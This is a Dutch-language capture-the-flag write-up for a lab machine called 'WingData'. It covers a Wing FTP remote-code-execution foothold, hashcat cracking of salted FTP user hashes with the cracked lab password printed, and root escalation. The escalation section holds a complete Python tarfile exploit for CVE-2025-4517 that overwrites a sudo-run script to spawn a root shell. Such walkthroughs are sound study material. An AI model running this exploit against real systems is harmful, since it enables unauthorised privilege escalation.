#import "/template.typ": article

#document(
  "/writeups/wingdata.html",
  title: "WingData",
  date: datetime(year: 2026, month: 2, day: 15),
  keywords: ("linux", "easy"),
)[
  #show: article

  Met ffuf ontdek ik al snel dat er een ftp.wingdata.htb subdomein is waar een
  verouderde `wingftp` draait. Eentje die vatbaar is voor CVE-2025-47812. Met
  een POC hiermee gelijk RCE+revshell te pakken.

  = Password cracking

  In `Data/1/users/*.xml` zijn een aantal users te vinden waaronder ook een user
  genaamd `Wacky` die ook in `/etc/passwd` staat. Volgens de #link(
    "https://www.wftpserver.com/help/ftpserver/index.html?administration.htm",
  )[WingFTP handleiding] moet er een salt toegevoegd worden aan de hash met
  daarin `WingFTP`.

  Dit in hashcat stoppen met de gevonden passwords hashes uit de XML bestanden
  en ik heb een hit op de `wacky` gebruiker.

  ```shell
  # hash.txt
  # wacky:32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca:WingFTP:!#7Blushing^*Bride5

  hashcat.txt \
      hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt \
      --username \
      -m 1410 \
      --show
  ```

  Met de `wacky:!#7Blushing^*Bride5` credentials heb ik ook SSH toegang.

  = Privesc

  Er is een sudo command dat uitgevoerd kan worden die iets met python en
  tarfiles doet. Nu staat hier een `tar.extractall(path=..., filter="data")`.
  Met wat rondzoeken kom ik op #link(
    "https://github.com/advisories/GHSA-4g4g-fqw4-prp2",
  )[CVE-2025-4138] uit. Nu nog uitzoeken hoe dit the exploiteren is.

  Met onderzoek kom ik wel meer CVE's tegen in deze module zoals:

  - CVE-2025-4517
  - CVE-2024-12718 (_valt af, alleen timestamp modificatie_)
  - CVE-2025-4330

  = CVE-2025-4517

  Uiteindelijk opgelost met deze CVE. Hierbij heb ik #link(
    "https://github.com/google/security-research/security/advisories/GHSA-hgqp-3mmf-7h8f",
  )[dit script] aangepast om het python bestand om de backups te maken te
  overschrijven. Omdat ik dit bestand met `sudo` mag uitvoeren kon ik een
  `import pty; pty.spawn("/bin/bash")` er in zetten waarna een bash als root
  opgestart wordt.

  Ter referentie het uiteindelijke script dat gebruikt is:

  ```python
  import tarfile
  import os
  import io
  import sys
  # 247 (55 on OSX) picked so the expanded path of dirs is 3968 bytes long (or 896
  # on OSX), leaving 128 bytes for a prefix and at least a few chars of the link
  comp = 'd' * (55 if sys.platform == 'darwin' else 247)
  steps = "abcdefghijklmnop"
  path = ""
  with tarfile.open("poc.tar", mode="x") as tar:
      # populate the symlinks and dirs that expand in os.path.realpath()
      for i in steps:
          a = tarfile.TarInfo(os.path.join(path, comp))
          a.type = tarfile.DIRTYPE
          tar.addfile(a)
          b = tarfile.TarInfo(os.path.join(path, i))
          b.type = tarfile.SYMTYPE
          b.linkname = comp
          tar.addfile(b)
          path = os.path.join(path, comp)

      # create the final symlink that exceeds PATH_MAX and simply points to the
      # top dir. this allows *any* path to be appended.
      # this link will never be expanded by os.path.realpath(), nor anything after it.
      linkpath = os.path.join("/".join(steps), "l"*254)
      l = tarfile.TarInfo(linkpath)
      l.type = tarfile.SYMTYPE
      l.linkname = ("../" * len(steps))
      tar.addfile(l)

      # make a symlink outside to keep the tar command happy
      e = tarfile.TarInfo("escape/flag")
      e.type = tarfile.SYMTYPE
      e.linkname = linkpath + "/../../restore_backup_clients.py"
      tar.addfile(e)

      # use the symlinks above, that are not checked, to create a hardlink
      # to a file outside of the destination path
      f = tarfile.TarInfo("pylink")
      f.type = tarfile.LNKTYPE
      f.linkname =  "escape/flag"
      tar.addfile(f)

      # now that we have the hardlink we can overwrite the file
      content = b"import pty;pty.spawn('/bin/bash')"
      c = tarfile.TarInfo("pylink")
      c.type = tarfile.REGTYPE
      c.size = len(content)
      tar.addfile(c, fileobj=io.BytesIO(content))
  ```
]
